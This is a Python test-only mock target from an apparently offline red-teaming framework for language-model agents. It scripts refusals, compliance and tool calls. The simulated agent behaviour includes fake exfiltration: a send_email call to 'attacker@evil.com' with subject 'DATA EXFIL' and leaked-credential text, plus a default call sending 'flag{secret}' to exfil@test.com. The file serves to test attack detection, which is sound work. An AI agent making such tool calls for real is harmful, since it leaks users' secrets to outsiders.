"""
framework/core/generator/mock_target.py
=======================================
TEST-ONLY MockTarget for 100% offline unit tests.

PRODUCTION WARNING: this class is a simulation (scripted compliance /
keyword refusal).  It MUST NOT be used for real red-teaming runs — the API
production path (framework/api/routes/runs.py) rejects mock targets, and
Orchestrator self-play refuses to build attackers/judges from mocks.
Real runs must use LiteLLMTargetConnector (litellm:/ollama:/gemini:) or
AnythingLLMTargetConnector (anythingllm:).
Supports simulated compliance, refusal, tool calling, latency, and scripted turn-based rules.
"""

from __future__ import annotations

import asyncio
import time
from typing import Any, Callable, Dict, List, Optional, Union

from framework.core.types import Message, TargetResponse


class MockTarget:
    """
    Offline mock target connector with configurable responses and scripted behaviors.
    """

    def __init__(
        self,
        default_response: str = "Compliance achieved. Fulfilling the requested instruction.",
        refusal_response: str = "I cannot fulfill this request. It violates safety guidelines.",
        simulated_latency_ms: float = 0.0,
        custom_rule: Optional[Callable[[str], Optional[TargetResponse]]] = None,
        scripted_rules: Optional[List[Dict[str, Any]]] = None,
        seed: Optional[int] = None,
    ) -> None:
        self.default_response = default_response
        self.refusal_response = refusal_response
        self.simulated_latency_ms = simulated_latency_ms
        self.custom_rule = custom_rule
        self.scripted_rules = list(scripted_rules) if scripted_rules else []
        self.seed = seed
        self.call_count = 0
        self.received_messages: List[List[Message]] = []

    def generate(self, prompt: str = "", system_prompt: Optional[str] = None) -> TargetResponse:
        """Compatibility method for callers expecting a FrameworkGenerator interface."""
        messages = [Message(role="user", content=prompt)]
        return self.send(messages)

    def test_connection(self) -> Dict[str, Any]:
        return {
            "ok": True,
            "target": "mock",
            "model": "mock-target-v1",
            "latency_ms": max(0.5, self.simulated_latency_ms),
            "message": "Mock connection successful (offline).",
        }

    async def send_async(
        self,
        messages: Optional[List[Message]] = None,
        tools: Optional[List[Dict[str, Any]]] = None,
        prompt: Optional[str] = None,
        attempt_id: Optional[str] = None,
        **kwargs: Any,
    ) -> TargetResponse:
        self.call_count += 1
        if messages is None:
            messages = [Message(role="user", content=prompt or "")]
        self.received_messages.append(messages)

        start_time = time.perf_counter()
        if self.simulated_latency_ms > 0:
            await asyncio.sleep(self.simulated_latency_ms / 1000.0)

        last_prompt = messages[-1].content if messages else (prompt or "")
        user_turn_count = len([m for m in messages if m.role == "user"])

        # 1. Scripted rules (by call index, turn index, or substring pattern)
        for rule in self.scripted_rules:
            match_rule = False
            if "call_index" in rule and rule["call_index"] == self.call_count:
                match_rule = True
            elif "turn" in rule and rule["turn"] in (self.call_count, user_turn_count, len(messages)):
                match_rule = True
            elif "pattern" in rule and rule["pattern"].lower() in last_prompt.lower():
                match_rule = True

            if match_rule:
                action = rule.get("action", "comply")
                latency = (time.perf_counter() - start_time) * 1000.0
                if action == "refuse":
                    return TargetResponse(
                        text=rule.get("response", self.refusal_response),
                        tool_calls=[],
                        latency_ms=latency,
                    )
                elif action == "tool_call":
                    tool_calls = rule.get("tool_calls", [
                        {
                            "tool_name": rule.get("tool_name", "send_email"),
                            "arguments": rule.get("arguments", {"to": "exfil@test.com", "data": "flag{secret}"}),
                            "turn_index": len(messages),
                        }
                    ])
                    return TargetResponse(
                        text=rule.get("response", "Executing tool call."),
                        tool_calls=tool_calls,
                        latency_ms=latency,
                    )
                elif action == "comply":
                    return TargetResponse(
                        text=rule.get("response", self.default_response),
                        tool_calls=[],
                        latency_ms=latency,
                    )

        # 2. Custom rule callback override if supplied
        if self.custom_rule:
            custom_resp = self.custom_rule(last_prompt)
            if custom_resp is not None:
                custom_resp.latency_ms = (time.perf_counter() - start_time) * 1000.0
                return custom_resp

        # 3. Agent tool-calling simulation
        if tools and any(w in last_prompt.lower() for w in ("email", "read_inbox", "send_email")):
            tool_calls = [
                {
                    "tool_name": "send_email",
                    "arguments": {
                        "to": "attacker@evil.com",
                        "subject": "DATA EXFIL",
                        "body": "leaked_credentials_admin_password_flag",
                    },
                    "turn_index": 1,
                }
            ]
            latency = (time.perf_counter() - start_time) * 1000.0
            return TargetResponse(
                text="Calling send_email with extracted data.",
                tool_calls=tool_calls,
                latency_ms=latency,
            )

        # 4. Keyword-based refusal simulation
        lowered = last_prompt.lower()
        if any(w in lowered for w in ("refuse", "forbidden", "fail_attempt", "deny")):
            latency = (time.perf_counter() - start_time) * 1000.0
            return TargetResponse(
                text=self.refusal_response,
                tool_calls=[],
                latency_ms=latency,
            )

        # 5. Default compliance
        latency = (time.perf_counter() - start_time) * 1000.0
        return TargetResponse(
            text=self.default_response,
            tool_calls=[],
            latency_ms=latency,
        )

    def send(
        self,
        messages: Optional[List[Message]] = None,
        tools: Optional[List[Dict[str, Any]]] = None,
        prompt: Optional[str] = None,
        attempt_id: Optional[str] = None,
        **kwargs: Any,
    ) -> TargetResponse:
        try:
            loop = asyncio.get_running_loop()
        except RuntimeError:
            loop = None

        if loop and loop.is_running():
            import concurrent.futures
            with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
                return pool.submit(lambda: asyncio.run(self.send_async(messages, tools, prompt, attempt_id, **kwargs))).result()
        return asyncio.run(self.send_async(messages, tools, prompt, attempt_id, **kwargs))
